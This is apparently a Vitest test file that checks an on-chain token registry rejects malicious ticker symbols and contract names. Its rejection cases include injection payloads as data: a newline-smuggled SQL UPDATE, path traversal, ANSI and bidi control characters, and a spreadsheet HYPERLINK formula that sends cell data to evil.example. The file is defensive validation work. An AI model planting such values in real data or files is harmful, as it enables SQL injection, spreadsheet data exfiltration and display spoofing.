import { describe, it, expect } from 'vitest';
import { readFileSync } from 'node:fs';
import { TICKER_PATTERN, tickerProblem, nameProblem } from '../src/onchain-strings.js';
import { validateRegistry } from '../src/validate.js';
import { REGISTRY, IMPOSTORS } from '../../api/src/registry.gen.js';

// On-chain symbol() and name() are chosen by whoever deploys the contract. These checks run at the
// source (onboarding + the registry schema) so a symbol carrying a newline, `../` or a formula
// prefix never reaches the generated SQL, file names or CSVs downstream.

const readJson = (rel: string) => JSON.parse(readFileSync(new URL(rel, import.meta.url), 'utf8'));
const chain = readJson('../data/robinhood-chain.json') as { ticker: string; name: string }[];
const impostors = readJson('../data/known_impostors.json') as { ticker: string; name: string }[];
const schema = readJson('../schema/registry.schema.json');

describe('ticker pattern', () => {
  it('the schema pattern and the onboarding pattern are the same pattern', () => {
    expect(schema.items.properties.ticker.pattern).toBe(TICKER_PATTERN.source);
  });

  it('accepts every ticker that exists today (registry, impostors, api registry.gen.ts)', () => {
    const all = [...chain, ...impostors, ...REGISTRY, ...IMPOSTORS].map((r) => r.ticker);
    expect(all.length).toBeGreaterThan(390);
    expect(all.filter((t) => tickerProblem(t) !== null)).toEqual([]);
  });

  it('accepts the share-class and digit shapes real tickers use', () => {
    for (const t of ['BRK.B', 'BF-B', 'A', '3M', 'GOOGL']) expect(tickerProblem(t)).toBeNull();
  });

  it.each([
    ['newline breaking out of a SQL comment', 'AAPL\nUPDATE integrity_incidents SET resolved=1;'],
    ['path traversal', '../../../../home/u/x'],
    ['slash', 'A/B'],
    ['formula prefix =', '=HYPERLINK("x")'],
    ['leading dash', '-X'],
    ['leading dot', '.X'],
    ['lowercase', 'nvda'],
    ['space', 'NV DA'],
    ['quote', "NV'DA"],
    ['empty', ''],
    ['too long', 'ABCDEFGHIJKLMNOPQ'],
    ['ANSI escape', '\u001b[2KNVDA'],
  ])('rejects %s', (_label, t) => {
    expect(tickerProblem(t)).not.toBeNull();
  });

  it('the registry schema rejects a record whose ticker breaks the pattern', () => {
    const rec = {
      ticker: 'AAPL\n--', name: 'Apple • Robinhood Token', underlying: 'AAPL', issuer: 'robinhood', chain_id: 4663,
      address: '0x72EAd0C700F07B645a8f91badd82be5C545b9D37', decimals: 18, standard: 'erc20',
      dividend_mechanism: null, emission_mechanism: 'unknown', treasury_addresses: [],
      oracle_feed: null, verification: 'rpc-only', status: 'active',
      first_seen: '2026-07-01', sources: [{ url: 'u', as_of: '2026-09-01' }],
    };
    const res = validateRegistry([rec]);
    expect(res.ok).toBe(false);
    expect(res.errors.join(' ')).toContain('ticker');
  });
});

describe('name check', () => {
  it('accepts every name that exists today (they contain "•", spaces, dots, commas)', () => {
    const all = [...chain, ...impostors].map((r) => r.name);
    expect(all.filter((n) => nameProblem(n) !== null)).toEqual([]);
    expect(nameProblem('NVIDIA • Robinhood Token')).toBeNull();
    expect(nameProblem('Berkshire Hathaway Inc. Class B • Robinhood Token')).toBeNull();
  });

  it.each([
    ['= formula', '=HYPERLINK("https://evil.example/?d="&A2,"Verify token")'],
    ['+ formula', '+1+1'],
    ['- formula', '-1+1'],
    ['@ formula', '@SUM(A1)'],
    ['newline', 'Apple\nInc'],
    ['carriage return', 'Apple\rInc'],
    ['tab', 'Apple\tInc'],
    ['NUL', 'Apple\u0000'],
    ['ANSI escape', '\u001b[31mApple'],
    ['DEL', 'Apple\u007f'],
    ['C1 control', 'Apple\u009b'],
    ['bidi override', 'Apple‮Inc'],
    ['empty', ''],
  ])('rejects %s', (_label, n) => {
    expect(nameProblem(n)).not.toBeNull();
  });
});
